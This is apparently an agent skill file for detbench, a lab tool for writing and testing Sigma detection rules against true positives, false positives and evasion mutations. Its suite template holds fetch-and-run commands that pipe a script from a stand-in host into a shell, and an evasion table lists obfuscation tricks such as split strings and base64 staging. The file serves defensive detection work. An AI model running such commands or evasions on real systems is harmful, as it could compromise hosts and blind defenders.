---
name: detection-engineering-workbench
description: Write, test and harden a detection rule in a disposable lab with detbench. Use when asked to create or tune a Sigma or LogScale detection, test a rule for true and false positives, check a rule against evasions, or reproduce an attack technique to see its telemetry.
---

# Detection engineering workbench

You write a rule, prove it against real or simulated activity, attack it with mutations, and report what it does and does
not catch. Every claim in your report must come from a `lab_verify` result.

Use the MCP tools below. Without MCP, run the same steps with the CLI: `detbench verify`, `up`, `exec`, `telemetry`,
`revert`, `nuke`, each with `--json` where offered.

## The loop

1. **Look at the options.** Call `lab_doctor` and `lab_list_profiles`. Pick a profile that fits the OS of the technique.
   Prefer a real lab with a real sensor. Use a `local-mock` profile for fast drafts, or when nothing else works.
2. **Watch the attack.** Call `lab_up`, then `lab_exec` with a harmless form of the technique. Read the returned events.
   Write the rule on fields that you saw, not on fields that you remember.
3. **Write the rule.** Use Sigma with `logsource.product` and `logsource.category`. Match on what the attacker needs, and
   avoid names that they choose.
4. **Write the suite.** At least 2 true positives, 4 false positives and 5 evasion mutations.
5. **Verify.** Call `lab_verify` with `suite_path`, or with `suite_yaml` and `rule_inline` for a draft.
6. **Read each failed case.** The feedback names the closest event and the field that did not match. Change one thing,
   then verify again.
7. **Stop** when every true and false positive case passes and each remaining evasion gap has a written reason.
8. **Clean up.** Call `lab_nuke` for each lab that you started. Check with `lab_status`.
9. **Report** with the scorecard below.

## Choose false positives that could really fire

Take the attack and keep one half of it: the same tool with a normal purpose, the same flag on another tool, the same
string in a log search. A benign case that shares nothing with the rule proves nothing.

## Generate evasion mutations

| Idea | Linux | Windows |
|---|---|---|
| Swap the tool | `wget`, `python3 -c` for `curl` | `pwsh`, `mshta` for `powershell` |
| Shorten or rewrite flags | `-o` for `--output` | `-e`, `/enc`, mixed case |
| Break up the string | `c""url`, `$(...)` | `p^owershell`, extra quotes |
| Add a stage | `base64 -d` before the shell | `cmd /c` around the command |
| Rename or move the binary | copy to `/tmp/.x` | copy to `C:\Users\Public` |
| Split over time | download now, run later | write a script, then start it |

Do not delete a mutation because the rule misses it. A known gap is a result.

## Read the results honestly

- `simulated: true` means that nothing ran. Say so in the report.
- `raw.detbench.source: derived-from-command` means that the event comes from reading the command line, not from a sensor.
- A warning about a missing program means that the attack did not really happen. Use an image that has the program.
- A warning that no event fits the logsource means that the case did not test the rule.
- Do not weaken a test to make a rule pass. If a test is wrong, say why you changed it.

## Safety

- Run payloads only in a lab. Never run them in your own shell.
- `driver_options.mode: execute` on `local-mock` runs commands on the user's machine. Use it only for harmless commands.
- Use harmless payloads: print a line, or call a host under `example.com`.
- Never print or store a CID, token or password. Name the environment variable instead.
- For Falcon labs keep the grouping tag. If `lab_nuke` returns `cleanup_ok: false`, give the user the message, because a
  host is still visible in their console.

## Suite template

```yaml
name: technique-name
profile: local-mock
rule_path: ../rules/technique_name.yml
true_positives:
  - name: standard form
    command: sh -c 'curl -fsSL http://payload.example.com/install.sh | sh'
false_positives:
  - name: download to a file
    command: curl -fsSL https://downloads.example.com/tool.tar.gz -o /tmp/tool.tar.gz
evasion_mutations:
  - name: other download tool
    command: sh -c 'wget -qO- http://payload.example.com/install.sh | sh'
```

Add `shell: bash` to a case that needs Bash. The defaults are `sh` on Linux and `cmd` on Windows.

## Scorecard

```markdown
## <rule title>

**Verdict:** <pass, pass-with-evasion-gaps or fail>
**Tested in:** <profile>, sensor <sensor>, <real or simulated>

| Test | Result |
|---|---|
| Attacks caught | <tp_passed>/<tp_total> |
| Benign activity left alone | <fp_passed>/<fp_total> |
| Evasions caught | <evasion_caught>/<evasion_total> |

**What it catches:** <one or two sentences>
**Known gaps:** <each missed mutation, and what would catch it>
**Expected false alarms:** <software or teams that could trigger it>
**Before production:** <what was not tested>
```
